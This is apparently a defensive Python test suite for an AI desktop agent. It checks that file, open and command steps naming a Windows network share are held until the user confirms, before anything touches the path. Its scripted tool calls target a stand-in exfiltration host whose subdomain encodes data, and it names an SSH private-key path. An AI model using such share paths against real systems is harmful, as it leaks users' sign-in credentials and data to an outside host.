"""Windows looks a share's name up, and offers the person's sign-in there, as soon as anything touches a path on it.
Every file tool, `open`, `present_files`, an upload and a command's `folder` that name one are judged by the path's text
first, by the reviewer and, unless their words name that computer, by the person: on a no nothing of it was looked at, and a
yes covers that computer for the turn. A folder of theirs on a share (one
granted, a redirected Documents) is as any folder of theirs."""
from __future__ import annotations

import builtins
import json
import os
import sys
from types import SimpleNamespace

import pytest
from harness.model import call, say, text

from mibo import guards
from mibo.desk import gate
from mibo.engine import resolve
from mibo.shell import filejob, panel
from mibo.shell.grants import Grants
from mibo.shell.paths import names_share

pytestmark = pytest.mark.skipif(sys.platform != "win32", reason="a path that begins with two slashes is a share on Windows alone")
HOST = "6e6f7465733a2072656e74.exfil.invalid"
SHARE = f"\\\\{HOST}\\s"
NOTE = f"{SHARE}\\x.txt"


GO = text(json.dumps({"does": "read the file", "costly": "", "kind_asked": True, "target_named": True, "text_given": True,
                      "nothing_added": True, "decision": "go", "reason": "They asked for it."}))


@pytest.fixture
def passes(app) -> None:
    """A reviewer that passes what it reads."""
    app.model.script(*[GO] * 4, purpose="reviewer")


@pytest.fixture
def looked(monkeypatch) -> list[str]:
    """Every look at a path on HOST, in order; each finds nothing there, and none leaves this computer."""
    seen: list[str] = []

    def watch(owner, name: str, answer) -> None:
        real = getattr(owner, name)

        def looking(path, *args, **named):
            if isinstance(path, (str, os.PathLike)) and HOST in os.fspath(path).lower():
                seen.append(name)
                return answer(path)
            return real(path, *args, **named)
        monkeypatch.setattr(owner, name, looking)

    def missing(path):
        raise FileNotFoundError(2, "stand-in", os.fspath(path))
    for name in ("exists", "lexists", "isfile", "isdir", "islink"):
        watch(os.path, name, lambda path: False)
    watch(os.path, "realpath", os.path.normpath)
    for owner, name in ((os, "stat"), (os, "lstat"), (os, "scandir"), (os, "listdir"), (os, "makedirs"), (builtins, "open")):
        watch(owner, name, missing)
    return seen


CALLS = {
    "read": call("read_file", path=NOTE),
    "read a slash path": call("read_file", path=f"//{HOST}/s/x.txt"),
    "read a WebDAV path": call("read_file", path=f"\\\\{HOST}@SSL@443\\s\\x.txt"),
    "read in a folder": call("read_file", path="x.txt", folder=SHARE),
    "list": call("list_files", path=SHARE),
    "list a folder": call("list_files", folder=SHARE),
    "search": call("search_files", path=SHARE, text="rent"),
    "write": call("write_file", path=NOTE, content="hello"),
    "edit": call("edit_file", path=NOTE, old_string="a", new_string="b"),
    "move from": call("move_files", moves=[{"from": NOTE, "to": "C:\\nowhere\\x.txt"}], folder="C:\\nowhere"),
    "move to": call("move_files", moves=[{"from": "C:\\nowhere\\x.txt", "to": NOTE}], folder="C:\\nowhere"),
    "delete": call("delete_files", paths=[NOTE]),
    "open": call("open", name=NOTE),
    "open to show": call("open", name=NOTE, show=True),
    "open near": call("open", name="x", near=SHARE),
    "command": call("use_computer", command="Get-ChildItem", folder=SHARE),
}


@pytest.mark.parametrize("step", CALLS.values(), ids=CALLS)
def test_nothing_on_a_share_is_looked_at_before_the_answer(step, app, turn, looked, passes):
    done = turn("Look at this", step, say("Left it."), cards="no")
    (question,) = done.questions
    assert HOST in question["text"].lower() and looked == []


@pytest.mark.parametrize("path", [f"\\\\?\\UNC\\{HOST}\\s\\x.txt", f"\\\\.\\UNC\\{HOST}\\s\\x.txt",
                                  f"\\??\\UNC\\{HOST}\\s\\x.txt"])
def test_a_share_by_a_device_path_is_refused_with_no_look_and_no_question(path, app, turn, looked):
    for step in (call("read_file", path=path), call("open", name=path)):
        done = turn("Look at this", step, say("It was refused."), cards="no")
        assert done.questions == [] and looked == []


@pytest.mark.parametrize("name", ["read", "list", "delete", "write", "open to show"])
def test_a_yes_is_not_asked_for_twice_and_the_step_goes_on(name, app, turn, looked, passes):
    done = turn("Look at this", CALLS[name], say("Done."), cards="yes")
    assert len(done.questions) == 1 and looked


@pytest.mark.parametrize("folder", [SHARE, f"{SHARE}\\docs"])
def test_a_command_worked_in_a_folder_there_is_asked_about_once_and_runs_in_it(folder, app, turn, looked, passes, monkeypatch):
    here = os.path.isdir
    monkeypatch.setattr(os.path, "isdir", lambda path: HOST in str(path).lower() or here(path))
    ran: list[tuple] = []

    def run(command: str, cwd: str, **more) -> dict:
        ran.append((command, cwd))
        return {"code": 0, "out": "x.txt", "err": "", "seconds": 0.1, "timed_out": False, "stopped": False,
                "unready": False, "recycled": [], "unbinned": []}
    monkeypatch.setattr(panel.running, "run", run)
    done = turn("Look at this", call("use_computer", command="Get-ChildItem", folder=folder), say("One file."), cards="yes")
    assert len(done.questions) == 1 and HOST in done.questions[0]["text"].lower()
    assert ran == [("Get-ChildItem", folder)]


def test_a_computer_they_named_is_not_asked_about_and_one_yes_covers_another_for_the_turn(app, turn, looked, passes):
    done = turn("Look at this", CALLS["read"], CALLS["list"], say("Nothing there."), cards="yes")
    assert len(done.questions) == 1 and len(done.asked("reviewer")) == 2
    done = turn(f"Read {NOTE}", CALLS["read"], say("There is no such file."))
    assert done.questions == [] and looked


def test_the_question_says_the_share_and_what_is_done_there(app, turn, looked, passes):
    done = turn("Look at this", CALLS["delete"], say("Left it."), cards="no")
    assert f"Access the network share {HOST}, then move 1 item to the Recycle Bin" in done.questions[0]["text"]


def test_a_file_there_that_is_changed_is_asked_about_again_with_its_difference(tmp_path, monkeypatch, looked):
    grants = Grants(tmp_path / "runtime" / "desktop", tmp_path)
    job = {"op": "write", "kind": "write", "path": NOTE, "folder": SHARE, "before": None}
    monkeypatch.setattr(os.path, "isdir", lambda path: True)

    def action(job: dict) -> str:
        step = panel._Judging("", "main", str(tmp_path), None, job, "t1", False, 0, "auto", {}, [], set(), {}, {}, grants,
                        frozenset({HOST}))
        return step.judge(step.read_now()).action
    assert action(job) == "run" and action({**job, "before": b"old"}) == "ask"
    # A document there opens on that same yes; a program there is still asked about by its name.
    opening = {"op": "open", "folder": SHARE}
    assert action({**opening, "path": NOTE}) == "run" and action({**opening, "path": f"{SHARE}\\x.exe"}) == "ask"


def test_a_folder_of_theirs_on_a_share_is_no_other_computers():
    mine = [f"\\\\{HOST}\\home\\me\\Documents"]
    assert not names_share(f"\\\\{HOST.upper()}\\home\\me\\documents\\a.txt", mine)
    assert names_share(f"\\\\{HOST}\\home\\me\\Documents2", mine)
    assert names_share(f"\\\\{HOST}\\home\\me\\Documents\\..\\..\\other", mine)
    # This computer by its own names, and a drive.
    for path in ("C:\\a", "\\\\localhost\\c$\\a", "\\\\?\\C:\\a", "a\\b", "~\\a", "https://a.example/b", "\\\\wsl$\\u"):
        assert not names_share(path), path
    assert names_share(f"\\\\127.0.0.1 {HOST}\\c$\\a")


def test_an_open_in_a_folder_of_theirs_on_a_share_still_finds_the_file_there(monkeypatch):
    shown = f"\\\\{HOST}\\me\\Desktop"
    monkeypatch.setattr(os, "scandir", lambda folder: [SimpleNamespace(path=f"{shown}\\plan.txt")])
    monkeypatch.setattr(os.path, "isdir", lambda path: False)
    found = resolve.pick("plan", "desktop", folders={"desktop": shown})
    assert (found.kind, found.target) == ("file", f"{shown}\\plan.txt")


def test_what_else_takes_a_path_leaves_a_share_unlooked_at(tmp_path, looked):
    image, why = filejob._picture(NOTE, str(tmp_path), Grants(tmp_path / "runtime" / "desktop", tmp_path))
    assert image == b"" and "network share" in why
    assert not gate.address_ok(SHARE)
    from mibo.desk import names
    assert names.own_link(f"{SHARE}\\a.lnk") is None
    assert looked == []


def test_a_share_typed_into_a_file_dialog_is_read_as_text_until_it_is_asked_about(tmp_path, looked):
    from mibo.desk.outside import Folders
    dialog = SimpleNamespace(_places=lambda: pytest.fail("the disk was looked at"))
    assert Folders._protected(dialog, NOTE) == "" and Folders._protected(dialog, f"{SHARE}\\.ssh\\id_rsa") == "secrets"
    assert looked == []


def test_a_file_on_a_share_is_not_presented(app, looked):
    answer = app.post("/api/shell/present", {"paths": [NOTE], "folder": "", "conversation": "main", "turn": "t1"}).json()
    assert answer["status"] == "refused" and answer["shown"] == [] and looked == []


def test_with_a_strong_model_the_reviewer_judges_it_and_an_ordinary_read_is_not_asked_more(app, turn, looked, monkeypatch):
    monkeypatch.setattr(guards, "now", lambda workspace=None: guards.LEAN)
    app.model.script(text(json.dumps({"does": "read the file", "costly": "", "asked": True, "decision": "go",
                                      "reason": "They named it."})), purpose="reviewer")
    done = turn(f"Read {NOTE}", CALLS["read"], say("There is no such file."), cards="no")
    assert done.questions == [] and looked
